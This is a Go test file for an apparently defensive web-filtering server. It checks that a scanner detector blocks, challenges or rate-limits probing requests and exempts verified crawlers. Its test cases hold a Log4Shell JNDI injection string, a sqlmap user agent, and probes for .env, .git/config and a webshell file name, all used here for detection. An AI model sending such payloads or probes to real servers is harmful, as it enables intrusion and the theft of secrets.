package server

import (
	"bytes"
	"net/http"
	"net/netip"
	"server_torii/internal/action"
	"server_torii/internal/config"
	"server_torii/internal/feature"
	"server_torii/internal/logx"
	"server_torii/internal/ratelimit"
	"server_torii/internal/rules"
	"strings"
	"testing"
	"time"
)

func TestV1CheckScanner(t *testing.T) {
	s := newV1Server(t)
	shop := s.configs.Get().Site("shop")
	shop.Scanner = &config.ScannerRule{Enabled: true, Actions: map[string]action.Action{
		"secrets.env":        action.ActionBlock,
		"exploits.log4shell": action.ActionBlock,
		"tools.attack":       action.ActionChallenge,
		"webshells.names":    action.ActionObserve,
	}}
	shop.CustomRules = &rules.CustomRules{Enabled: true, Rules: []*rules.Rule{
		customRule(t, "docs", action.ActionSkip, `starts_with(http.request.uri.path, "/docs/")`, "Scanner"),
		customRule(t, "devices", action.ActionBlock, `torii.scanner wildcard "devices.*"`),
	}}

	for _, tt := range []struct {
		name, uri string
		headers   map[string]string
		code      int
		decision  string
		reason    string
	}{
		{"block", "/.env", nil, http.StatusForbidden, "block", "Scanner:secrets.env"},
		{"block, escaped", "/api/%2eenv", nil, http.StatusForbidden, "block", "Scanner:secrets.env"},
		{"block on a header", "/", map[string]string{"X-Api-Version": "${jndi:ldap://203.0.113.9/a}"}, http.StatusForbidden, "block", "Scanner:exploits.log4shell"},
		{"challenge", "/", map[string]string{"User-Agent": "sqlmap/1.7"}, http.StatusServiceUnavailable, "challenge", "Scanner:tools.attack"},
		{"block before challenge", "/.env", map[string]string{"User-Agent": "sqlmap/1.7"}, http.StatusForbidden, "block", "Scanner:secrets.env"},
		{"observe", "/alfa.php", nil, http.StatusNoContent, "pass", ""},
		{"rule without an action", "/.git/config", nil, http.StatusNoContent, "pass", ""},
		{"ordinary request", "/ok", nil, http.StatusNoContent, "pass", ""},
		{"skipped by a custom rule", "/docs/.env", nil, http.StatusNoContent, "pass", ""},
		{"found by a custom rule", "/HNAP1/", nil, http.StatusForbidden, "block", "CustomRules:devices"},
		{"switched off by the connector", "/.env", map[string]string{headerFeatures: "-scanner"}, http.StatusNoContent, "pass", ""},
		{"field with the check switched off", "/HNAP1/", map[string]string{headerFeatures: "-scanner"}, http.StatusForbidden, "block", "CustomRules:devices"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			headers := map[string]string{
				headerSite: "shop", headerClientIP: "203.0.113.5", headerURI: tt.uri, headerHost: "shop.example", "User-Agent": "Mozilla/5.0",
			}
			for name, value := range tt.headers {
				headers[name] = value
			}
			rec := v1Get(s, v1CheckPath, headers)
			if rec.Code != tt.code || rec.Header().Get(headerDecision) != tt.decision {
				t.Errorf("got %d %q, want %d %q", rec.Code, rec.Header().Get(headerDecision), tt.code, tt.decision)
			}
			if got := rec.Header().Get(headerReason); got != tt.reason {
				t.Errorf("reason = %q, want %q", got, tt.reason)
			}
		})
	}

	// Switched off for the site, the connector can still ask for it.
	shop.Scanner.Enabled = false
	headers := map[string]string{headerSite: "shop", headerClientIP: "203.0.113.5", headerURI: "/.env"}
	if rec := v1Get(s, v1CheckPath, headers); rec.Header().Get(headerDecision) != "pass" {
		t.Errorf("switched off: decision %q", rec.Header().Get(headerDecision))
	}
	headers[headerFeatures] = "+scanner"
	if rec := v1Get(s, v1CheckPath, headers); rec.Header().Get(headerReason) != "Scanner:secrets.env" {
		t.Errorf("switched on by the connector: reason %q", rec.Header().Get(headerReason))
	}
}

func TestFeatureOverridesScannerBit(t *testing.T) {
	rs := featureControlRuleSet()
	bit := feature.Scanner.ControlMask()
	if featureBits(rs, "")&bit != 0 || featureBits(rs, "+scanner")&bit == 0 {
		t.Fatal("+scanner does not switch the check on")
	}
	rs.Scanner.Enabled = true
	if featureBits(rs, "")&bit == 0 || featureBits(rs, "-scanner")&bit != 0 {
		t.Fatal("-scanner does not switch the check off")
	}
}

// The first matches of a client are let through; the one above the limit is blocked, and with
// it whatever the client asks for next.
func TestV1CheckScannerHitLimit(t *testing.T) {
	var out bytes.Buffer
	s := newV1Server(t)
	s.rt.Logs = logx.To(&out)
	engine := action.NewActionRuleEngine(time.Minute)
	defer engine.Stop()
	s.rt.ActionRuleEngine = engine
	shop := s.configs.Get().Site("shop")
	shop.Scanner = &config.ScannerRule{
		Enabled:       true,
		Actions:       map[string]action.Action{"secrets.env": action.ActionBlock},
		HitLimit:      ratelimit.Rates{{Limit: 3, Window: 300}},
		BlockDuration: 10 * time.Minute,
	}
	s.rt.ResizeSites(s.configs.Get().CounterWindows())

	get := func(ip, uri string) (decision, reason string) {
		h := v1Get(s, v1CheckPath, map[string]string{headerSite: "shop", headerClientIP: ip, headerURI: uri}).Header()
		return h.Get(headerDecision), h.Get(headerReason)
	}
	for i := range 3 {
		if decision, reason := get("203.0.113.5", "/.env"); decision != "pass" || reason != "" {
			t.Fatalf("match %d: %q %q, want pass", i+1, decision, reason)
		}
	}
	if decision, _ := get("203.0.113.5", "/ok"); decision != "pass" {
		t.Fatalf("ordinary request below the limit: %q", decision)
	}
	if decision, reason := get("203.0.113.5", "/.env"); decision != "block" || reason != "Scanner:secrets.env" {
		t.Fatalf("match 4: %q %q", decision, reason)
	}
	if got := out.String(); !strings.Contains(got, ` verdict=block reason=Scanner:secrets.env note="hit_limit 3/300s" `) {
		t.Fatalf("events = %s", got)
	}
	if decision, reason := get("203.0.113.5", "/ok"); decision != "block" || reason != "ActionRule" {
		t.Fatalf("ordinary request of the blocked client: %q %q", decision, reason)
	}
	if decision, _ := get("203.0.113.6", "/ok"); decision != "pass" {
		t.Fatalf("another client: %q", decision)
	}
}

// confirmedCrawlers confirms every crawler, as DNS does for a real one.
type confirmedCrawlers struct{}

func (confirmedCrawlers) Verify(netip.Addr, string, []string) (bool, error) { return true, nil }

// A crawler VerifyBot confirms follows links to anything, and is never judged by Scanner.
// 216.73.216.10 is in a network Anthropic publishes for ClaudeBot.
func TestVerifiedCrawlerIsNotAScanner(t *testing.T) {
	const (
		googlebot = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
		claudeBot = "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; ClaudeBot/1.0; +claudebot@anthropic.com)"
	)
	for _, tt := range []struct {
		name, ua, ip string
		verify       bool
		decision     string
		counted      int64
	}{
		{"confirmed by DNS", googlebot, "66.249.66.1", true, "pass", 0},
		{"confirmed by address", claudeBot, "216.73.216.10", true, "pass", 0},
		{"not confirmed", claudeBot, "192.0.2.1", true, "pass", 1},
		{"VerifyBot switched off", googlebot, "66.249.66.1", false, "pass", 1},
	} {
		t.Run(tt.name, func(t *testing.T) {
			s := newV1Server(t)
			s.rt.Crawlers = confirmedCrawlers{}
			shop := s.configs.Get().Site("shop")
			shop.VerifyBotRule = &config.VerifyBotRule{Enabled: tt.verify, Bots: config.AllBots()}
			shop.Scanner = &config.ScannerRule{
				Enabled:  true,
				Actions:  map[string]action.Action{"secrets.env": action.ActionBlock},
				HitLimit: ratelimit.Rates{{Limit: 1, Window: 60}},
			}
			s.rt.ResizeSites(s.configs.Get().CounterWindows())
			headers := map[string]string{headerSite: "shop", headerClientIP: tt.ip, headerURI: "/.env", "User-Agent": tt.ua}
			if got := v1Get(s, v1CheckPath, headers).Header().Get(headerDecision); got != tt.decision {
				t.Errorf("decision = %q, want %q", got, tt.decision)
			}
			if got := s.rt.LimitersFor("shop").ScannerHitLimitCounter.Load().Query(tt.ip, 60); got != tt.counted {
				t.Errorf("%d matches counted, want %d", got, tt.counted)
			}
			// Above the limit only the client that is no confirmed crawler is blocked.
			want := "pass"
			if tt.counted > 0 {
				want = "block"
			}
			if got := v1Get(s, v1CheckPath, headers).Header().Get(headerDecision); got != want {
				t.Errorf("second request: decision = %q, want %q", got, want)
			}
		})
	}
}

// sharedRules counts the rules the node shares with its peers.
type sharedRules int

func (s *sharedRules) ShareRule(string, action.RuleKind, string, action.Action, time.Duration) { *s++ }

// A client that is blocked is stopped before Scanner: what it goes on to probe is not counted,
// and neither prolongs the block nor tells the peers again.
func TestScannerDoesNotBlockTwice(t *testing.T) {
	for name, limit := range map[string]ratelimit.Rates{"without a limit": nil, "with a limit": {{Limit: 1, Window: 60}}} {
		t.Run(name, func(t *testing.T) {
			const ip = "203.0.113.5"
			var out bytes.Buffer
			var shared sharedRules
			s := newV1Server(t)
			engine := action.NewActionRuleEngine(time.Minute)
			defer engine.Stop()
			s.rt.Logs, s.rt.ActionRuleEngine, s.rt.Peers = logx.To(&out), engine, &shared
			s.configs.Get().Site("shop").Scanner = &config.ScannerRule{
				Enabled:       true,
				Actions:       map[string]action.Action{"secrets.env": action.ActionBlock},
				HitLimit:      limit,
				BlockDuration: time.Minute,
			}
			s.rt.ResizeSites(s.configs.Get().CounterWindows())
			probe := func() (decision, reason string) {
				h := v1Get(s, v1CheckPath, map[string]string{headerSite: "shop", headerClientIP: ip, headerURI: "/.env"}).Header()
				return h.Get(headerDecision), h.Get(headerReason)
			}

			for range limit {
				if decision, _ := probe(); decision != "pass" {
					t.Fatalf("below the limit: %q", decision)
				}
			}
			if decision, reason := probe(); decision != "block" || reason != "Scanner:secrets.env" {
				t.Fatalf("above the limit: %q %q", decision, reason)
			}
			for range 5 {
				if decision, reason := probe(); decision != "block" || reason != "ActionRule" {
					t.Fatalf("blocked client: %q %q, want it stopped by ActionRule", decision, reason)
				}
			}
			if shared != 1 || strings.Count(out.String(), "client blocked") != 1 {
				t.Fatalf("the client was blocked again: shared %d times, events %s", shared, out.String())
			}
			if len(limit) > 0 {
				if got := s.rt.LimitersFor("shop").ScannerHitLimitCounter.Load().Query(ip, 60); got != 0 {
					t.Fatalf("%d matches of a blocked client were counted", got)
				}
			}
		})
	}
}
